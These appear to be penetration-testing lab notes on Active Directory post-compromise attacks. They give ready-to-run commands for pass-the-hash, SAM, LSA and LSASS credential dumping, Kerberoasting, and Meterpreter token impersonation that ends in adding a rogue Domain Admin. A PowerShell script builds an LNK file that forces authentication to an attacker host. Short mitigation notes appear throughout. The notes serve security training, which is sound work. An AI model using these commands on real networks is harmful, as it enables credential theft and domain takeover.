# Introduction
Post-compromise attacks involve exploiting an established foothold in an Active Directory environment to expand access, escalate privileges, and compromise additional systems. Common techniques include credential dumping, Kerberoasting, Pass-the-Hash, token impersonation, and lateral movement to achieve broader domain access.

# Pass Attacks
## Pass the Password / Pass the Hash
Pass-the-Password uses captured plaintext credentials to authenticate to other systems, while Pass-the-Hash (PtH) uses an account's NTLM password hash without recovering the original password. Both techniques can enable lateral movement across domain-joined systems when the compromised account has sufficient access.

Methods:
1. Pass the password, Pass around the SMB in our network. 
	`crackmapexec smb <ip/cidr> -u <user> -d <domain> -p <password>`
2. Grab some local hashes
	1.  on Metasploit, use `exploit/windows/smb/psexec`
		In the `meterpreter session` > `hashdump`
	2. Or, using `impacket-secretsdump`
		`impacket-secretsdump ECORP.local/EAlderson:EA@DU443@<ip>`
3. Pass the Hash
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth`
	we can also dump the the SAM hashes:
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth --sam`
	enumerate shares:
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth --shares`
	dumping the LSA (local security authority) secrets:
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth --lsa`
	(list crackmapexec smb modules):
	`crackmapexec smb -L`
	dumping lsass with lsassy:
	`crackmapexec smb <ip/cidr> -u <user> -H <hash> --local-auth -M lsassy`

Hands-on:
> CrackMapExec
1. Authenticated to multiple domain systems and identified hosts accessible with the compromised credentials (via Password)
	`crackmapexec smb 192.168.122.0/24 -u EAlderson -d ECORP.local -p EA@DU443`
2. Authenticated to multiple domain systems and identified hosts accessible with the compromised credentials (via NTLMv1 Hash)
	`crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth`
3. Dump out the SAM password hashes from the compromised workstations
	`crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth --sam`
4. Dump out the SMB shares listing from the compromised workstations
	`crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth --shares`
5. Dump out the LSA secrets from the compromised workstations
	`crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth --lsa`
6. Dump out Kerberos tickets and additional credential material from active sessions via accessed LSASS memory on targeted workstation
	> For Running module Lsassy... crackmapexec seems to be out-dated -

	`crackmapexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth -M lsassy`
	> For current date... use `NetExec` aka `nxc` -
	
	`netexec smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth -M lsassy`
	OR
	`nxc smb 192.168.122.0/24 -u administrator -H <ntlmv1-hash> --local-auth -M lsassy`
7. Access `crackmapexec` database which is used to manage and query information collected during penetration-testing engagements.
	run : `cmedb`

Hands-on:
> NetExec aka nxc

> For the Hands-on, Just replace `crackmapexec` with `netexec` or `nxc` in the previous hands-on series.
> For accessing NetExec DB run : `nxcdb` . Since here we attempted SMB, use `proto smb`

## Pass the Password / Hash (Mitigation/remediation)
Hard to completely prevent, but we can make it more difficult for an attacker:

- **Limit Account Re-use:**
  - Avoid re-using local admin passwords.
  - Disable Guest and Administrator accounts.
  - Limit who is a local administrator (least privilege).

- **Utilize Strong Passwords:**
  - The longer, the better (>14 characters).
  - Avoid using common words.
  - Prefer long sentences (passphrases).

- **Privilege Access Management (PAM):**
  - Check out/in sensitive accounts when needed.
  - Automatically rotate passwords on check-out and check-in.
  - Limits Pass-the-Hash attacks, as hashes/passwords are strong and constantly rotated.
  - Examples - CyberArk, Beyond Trust, Delinea, WALLIX, Microsoft Entra PIM, etc





# Dumping and Cracking Hashes
Extracting password hashes from Active Directory-related sources such as **LSASS memory, the SAM database, and NTDS.dit**, then attempting offline password recovery using tools like **Hashcat** and **John the Ripper**. Recovered credentials can enable privilege escalation, lateral movement, and further domain compromise.

Hands-on:
1. running `impacket-secretsdump` for dumping the hashes
	**via passwords**...
	`impacket-secretsdump ECORP.local/EAlderson:'EA@DU443'@192.168.122.244`
	**via hashes**...
	`impacket-secretsdump administrator:@192.168.122.172 -hashes <NTLMv1_hash>`
	...extracted SAM NTLM hashes, DCC2 cached domain hashes, LSA secrets, machine-account credentials, DPAPI_SYSTEM keys, and NL$KM.

attack path:
```
llmnr -> EAlderson hash -> cracked -> sprayed/pass the password -> found new login -> secretsdump those logins -> local admin hashes -> respray the network with local accounts

# Lateral, Lateral, Lateral Movement Until you Find the Vertical Movement
```

> We can Crack the hashes as well.
> (NTLM) Just we'll need the NT part of the Hash

# Kerberoasting Attacks
Kerberoasting is an Active Directory attack that requests Kerberos service tickets (TGS) for accounts associated with Service Principal Names (SPNs) aka Service Accounts (here, SQLService). The ticket data can be extracted and cracked offline using tools like **Hashcat**, potentially revealing weak service account passwords and enabling privilege escalation or lateral movement.

![[Kerberoasting Attack Path.png]]

> Domain Controller (DC)
> Ticket Granting Ticket (TGT)
> Service Principal Name (SPN)
> Ticket Granting Service (TGS)
> Key Distribution Center (KDC)
> Reference : https://medium.com/@Shorty420/kerberoasting-9108477279cc

Hands-on:
1. `impacket-GetUserSPNs ECORP.local/EAlderson:EA@DU443 -dc-ip 192.168.122.75 -request` and grab the hash.
2. Try cracking it using Hashcat.
3. If it happens to be domain admin (mostly service accounts are) then it's a big win.

#### Kerberoasting Mitigation -
Mitigation strategies:
- Strong Passwords
- Least Privilege 
#### Troubleshooting: Kerberos Clock Skew Error (KRB_AP_ERR_SKEW)

**Error encountered:**

```
[-] CCache file is not found. Skipping...
[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Cause:**

Kerberos authentication is time-sensitive. The Kali machine and the Domain Controller (DC) must have synchronized clocks.

By default, Kerberos allows a maximum clock difference of **5 minutes (300 seconds)**.

If the time difference exceeds this limit, the Domain Controller rejects the Kerberos authentication request.

**Solution: Synchronize Kali's time with the Domain Controller.**

**Step 1: Check the DC's time**

Run the following command on Kali:

```
sudo ntpdate -q 192.168.122.75
```

- `-q` means query only.
    
- It checks the time difference between Kali and the DC without modifying Kali's clock.
    

**Step 2: Disable automatic NTP synchronization temporarily**

```
sudo timedatectl set-ntp false
```

This prevents another time synchronization service from interfering while manually updating the clock.

**Step 3: Synchronize Kali's clock with the DC**

```
sudo ntpdate 192.168.122.75
```

This retrieves the DC's time and adjusts Kali's system clock accordingly.

**Step 4: Verify the updated time**

```
date
```

Check that Kali's time now matches the Domain Controller's time.

**Step 5: Retry the GetUserSPNs command**

```
impacket-GetUserSPNs 'ECORP.local/EAlderson:EA@DU443' -dc-ip 192.168.122.75 -request
```

The Kerberos request should now proceed without the clock-skew error, assuming the other authentication requirements are satisfied.

**Important Notes:**

- Kerberos uses timestamps to prevent replay attacks.
    
- The default maximum allowed clock difference is 5 minutes.
    
- In Active Directory environments, domain-joined machines normally synchronize their clocks through the domain time hierarchy.
    
- The `CCache file is not found` warning is generally harmless when authenticating with a username and password.
    
- Manual synchronization fixes the immediate issue but does not guarantee permanent synchronization.
    

**Key Takeaway:**

Whenever you encounter `KRB_AP_ERR_SKEW`, check the time synchronization between your attacking machine (Kali) and the Domain Controller first.

**Remember:**

```
Kali Time != DC Time
        |
        v
Kerberos Authentication Failure
        |
        v
Synchronize Kali with DC
        |
        v
Retry Kerberos Authentication
```


# Token Impersonation
Token impersonation involves stealing or impersonating an existing Windows access token to execute processes under another user's security context. Attackers can abuse privileges such as `SeImpersonatePrivilege` to impersonate higher-privileged users, potentially escalating from a low-privileged account to SYSTEM.

**What are Tokens?**
Temporary keys that allow you access to a system/network without having to provide credentials each time you access a file. `Think of it as cookies for computers`
**Two Types:**
- Delegate - Created for logging into a machine or using Remote Desktop
- Impersonate - `non-interactive` such as attaching a network drive or a domain logon script

**Why is it Bad?**
1. Token Impersonation
	Pop a shell and load Incognito module
	Attempt to dump hashes as non-Domain Admin (mimikatz)

**What if Domain Admin token was Available?**
1.  Token Impersonation
	Identify Domain Administrator
	Impersonate our Domain Administrator
	Attempt to dump hashes as Domain Admin
2. Adding new User as Domain admin (Phillip Price)
	Create User : `net user /add phillip PP@DA2022 /domain`
	Add to Domain Admins group : `net group "Domain Admins" phillip /ADD /DOMAIN` 
	Compromise Domain Controller, Dump Secrets....


Hands-on:
1. Pop up Msfconsole
2. use `exploit/windows/smb/psexec` also set payload `windows/x64/meterpreter/reverse_tcp`
3. `set rhosts 192.168.122.244`
4. `set smbuser EAlderson`
5. `set smbpass EA@DU443`
6. `set smbdomain ECORP.local`
7. run...
8. In meterpreter shell... `load incognito`
9. `list_tokens -u`
10. `impersonate_token ECORP\\EAlderson`
11. Successfully Impersonated the Token... to verify.. pop a `shell` 
12. `rev2self` Calls RevertToSelf() on the remote machine - To return back to normal
13. Now, on `ElliotA` login as administrator - `ECORP\administrator:Pass123!`
14. `list_tokens -u`
	We find our administrator token - `ECORP\administrator`
15. `impersonate_token ECORP\\Administrator`
16. pop the `shell` , check user `whoami`
17. Adding new User as Domain admin (Phillip Price)
	Create User : `net user /add phillip PP@DA2022 /domain`
	Add to Domain Admins group : `net group "Domain Admins" phillip /ADD /DOMAIN` 
18. Compromise Domain Controller, Dump Secrets....
	pop a new terminal in kali and run....
	`impacket-secretsdump ECORP.local/phillip:'PP@DA2022'@192.168.122.75`
	This is pointing to Domain Controller, it will only dump secrets if the user is a part of Domain Admins group (which it is)
![[192.168.122.75.secretsdump_via_ImpersonateUser-phillip.png]]


#### Token Impersonation Mitigation Strategies -
1. Limit user/group token creation permission
2. Account tiering
3. Local admin restriction

# LNK File Attacks

LNK file attacks abuse malicious Windows shortcut (`.lnk`) files to execute attacker-controlled commands or trigger payloads when a user interacts with them. Attackers can exploit shortcut execution behavior to gain code execution, capture authentication hashes, or establish an initial foothold in an Active Directory environment.

Resource:
```powershell
$objShell = New-Object -ComObject WScript.shell

$lnk = $objShell.CreateShortcut("C:\test.lnk")

$lnk.TargetPath = "\\192.168.138.149\@test.png"

$lnk.WindowStyle = 1

$lnk.IconLocation = "%windir%\system32\shell32.dll, 3"

$lnk.Description = "Test"

$lnk.HotKey = "Ctrl+Alt+T"

$lnk.Save()
```
1. Additional resources for forced authentication:  
	[https://www.ired.team/offensive-security/initial-access/t1187-forced-authentication#execution-via-.rtf](https://www.ired.team/offensive-security/initial-access/t1187-forced-authentication#execution-via-.rtf)

